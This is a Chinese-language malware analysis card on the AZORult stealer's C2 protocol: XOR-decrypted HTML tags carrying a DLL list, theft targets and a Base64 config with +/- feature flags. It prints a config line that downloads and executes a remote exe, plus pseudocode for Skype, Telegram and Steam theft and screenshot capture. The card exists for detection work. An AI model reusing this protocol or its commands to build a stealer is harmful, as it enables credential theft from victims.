---
id: code-analysis-reverse-windows-azorult-c2-html-tag-protocol-config-flags
title: AZORult 变种 C2 响应三段式 HTML 标签协议：<n> 下发 DLL 清单、<d> 下发窃密目标信息、<c> Base64 核心配置，配置用 + / - 字符位开关与 L / I 制表符命令驱动行为
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: azorult-c2-html-tag-protocol-config-flag-commands
tags:
- windows
- malware-analysis
- azorult
- stealer
- c2
- protocol
- config
- reverse-engineering
- xor
- base64
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1395
  verified_at: '2026-12-19T20:54:29+08:00'
  notes: 已对照原文与图 08/10/15/16 核对：C2 响应 XOR 解密为 HTML 后 <n>/<d>/<c> 三段（<c> Base64 解码）、配置 ++++++-+-+、L/I 制表符命令、C2Config 偏移 4/5/6/7 对应 Skype/Telegram/Steam/截屏 src.jpg 均一致；dedup top 候选均 related 非同一链；无受影响版本。
url: /docs/code-analysis/reverse/windows/code-analysis-reverse-windows-azorult-c2-html-tag-protocol-config-flags/
draft: false
kb_aliases:
- AZORult C2 协议
- n d c 三段式 C2 响应
- C2 配置 +/- 开关
- C2 配置位图开关解析
- plugin-update.space 下载命令
- C2 HTML 标签分包
---

## 一句话结论

AZORult 变种的 C2 响应先经 XOR 解密并校验，得到的是一段 HTML 内容，按三段自定义标签分包：`<n></n>` 是 48 个合法 DLL 的文件清单（落到临时目录供窃密加载）、`<d></d>` 是应用路径/注册表/凭证文件名等窃密目标信息、`<c></c>` 经 Base64 解码得到核心配置；配置文本以 `+`/`-` 字符按固定偏移逐位启用/禁用窃密功能（如偏移 4/5/6/7 对应 Skype/Telegram/Steam/截屏），并以制表符分隔的命令行（`L` 下载执行 URL 文件、`I` 收集主机 IP）下发动作。

## 原理

- **C2 请求**：样本把哈希编码的机器 GUID、Windows 产品名、用户名、计算机名组成的唯一受害者 ID 加密后 POST 到 `/1/index.php`；C2 流量经过混淆以绕过 IPS。
- **C2 响应解密与校验**：响应内容经 XOR 解密并校验后是一段 HTML 文本，不是普通下载列表，而是样本的“工作指令”。
- **三段标签**（原文描述 + 流程示意图）：
  - `<n></n>`：48 个合法 DLL 的文件清单，样本把它们下载到 `%AppData%\Local\Temp\<随机目录>`（如 `2fda`），包含 `nss3.dll`、`mozglue.dll`、`softokn3.dll`、`nssdbm3.dll`、`freebl3.dll`、`msvcp140.dll`、`vcruntime140.dll`、`ucrtbase.dll`、`api-ms-win-crt-*.dll` 等，供后续调用 NSS / sqlite3 接口窃密。
  - `<d></d>`：应用路径、相关注册表和凭证文件名等“应用信息”，用于信息窃取。
  - `<c></c>`：Base64 解码后得到核心配置（C2 配置），决定启用哪些恶意行为。
- **配置格式**：配置首行是 `+`/`-` 位图（样本中为 `++++++-+-+`），随后是 `命令<TAB>参数...` 行，例如 `L<TAB>plugin-update.space/download/10.17.18.exe<TAB>-<TAB>AU`、`I<TAB>?<TAB>reserved`。
- **开关语义**：代码直接判断配置串固定偏移处的字符：`*(*C2Config + 4) == '+'` → Skype 窃取；`+5` → Telegram（`%appdata%\Telegram Desktop\tdata\` 的 `D877F783D5*.map*`）；`+6` → Steam；`+7` → 截屏（GetSystemMetrics + CaptureScreen 保存 `src.jpg`）。`+` 启用、`-` 禁用；`I` 请求 `ip-api.com/json` 收集主机 IP；`L` 从远程 URL 下载并执行文件。
- **为什么这样设计**：把能力开关、目标清单与依赖 DLL 全部放在服务端下发，同一份样本可按配置切换行为、按需更新，也便于规避基于固定特征的分析；对分析者而言，解密 `<c>` 即可还原该样本的完整能力面。

## 触发条件

- 主机已感染该 AZORult 变种且能访问 C2。
- C2 响应可被样本 XOR 解密并通过校验（HTML 内容含 `<n>/<d>/<c>` 结构）。
- C2 配置中相应偏移为 `+` 时才触发对应功能。

## 利用步骤

（分析/检测视角）

1. 抓包或动态提取样本的 C2 请求/响应；对响应按样本逻辑做 XOR 解密，得到 HTML。
2. 按 `<n>`、`<d>`、`<c>` 三个标签切出三段；`<n>` 的 DLL 清单与 `%AppData%\Local\Temp\<随机目录>` 下释放的合法 DLL 一一对应。
3. 对 `<c>` 做 Base64 解码得到配置文本：首行为 `+`/`-` 位图，随后是 `L<TAB><url>...`、`I<TAB>...` 等命令。
4. 按偏移读开关：`C2Config[4]`→Skype，`[5]`→Telegram，`[6]`→Steam，`[7]`→截屏 `src.jpg`。
5. 以解出的配置与命令作为 IOC 做检测与封禁（如 URL `plugin-update.space/download/10.17.18.exe`、`ip-api.com/json`、POST `/1/index.php`）。

## PoC

无 PoC（原文为恶意样本分析报告，未给出可运行样本）。

```text
C2 配置样本（原文截图中样本内嵌的配置形态）:
++++++-+-+
L	plugin-update.space/download/10.17.18.exe	-	AU
I	?	reserved
```

```c
// 配置开关的判定方式（样本伪代码示意）
if ( *(*C2Config + 7) == '+' ) {           // 偏移 7：截屏
    ScreenHeight = GetSystemMetrics(SM_CYSCREEN);
    ScreenWidth  = GetSystemMetrics(SM_CXSCREEN);
    CaptureScreen(ScreenWidth, ScreenHeight, 0, var, 50, L"image/jpeg", ...);  // 输出 src.jpg
}
if ( *(_BYTE *)(*(_DWORD *)v168 + 4) == 0x2B ) sub_414838((int)L"Skype");      // 偏移 4
if ( *(_BYTE *)(*(_DWORD *)v168 + 5) == 0x2B ) fn_findAndCopyFile(L"%appdata%\\Telegram Desktop\\tdata\\", L"D877F783D5*,map*", L"Telegram", ...);  // 偏移 5
if ( *(_BYTE *)(*(_DWORD *)v168 + 6) == 0x2B ) sub_414A90(L"Steam");          // 偏移 6
```

## 变体与关联

- **关联**：`code-analysis-reverse-windows-azorult-stealer-config-target-list`（同家族的 C2 配置窃密目标清单：Firefox/Thunderbird NSS、32 个 Chromium 系浏览器 SQL、钱包路径等）——那卡聚焦配置内容代表的窃密目标，本卡聚焦 C2 响应的 `<n>/<d>/<c>` 标签协议与配置开关/命令语义。
- **关联**：`code-analysis-reverse-windows-azorult-weighted-keybuf-url-decrypt`（AZORult 3.3 的 URL 权重表解码）。
- **变体**：不同 AZORult 变种/构建的响应标签、配置位图长度与偏移语义可能不同；`<n>` 的 DLL 清单随配置变化。
- **边界**：无 C2 通信或样本未解密响应时取不到该配置；配置只能在样本运行时从响应中解密得到。

## 检测与防御

- **检测**：HTTP POST 到 `/1/index.php` 且响应经 XOR 后含 `<n>...</n><d>...</d><c>...</c>` 结构；`%AppData%\Local\Temp\<随机目录>` 出现 `nss3.dll`/`mozglue.dll`/`softokn3.dll` 等合法 DLL 并被加载；主机向 `ip-api.com/json` 发起 GET；访问 `plugin-update.space` 等下载域。
- **网络封禁**：阻断 C2 IP/域名与上述命令 URL；对异常 POST 后跟随的 HTML 响应做内容检验。
- **EDR**：监控临时目录 DLL 落地与 LoadLibrary、NSS/sqlite3 接口针对浏览器数据的调用链。
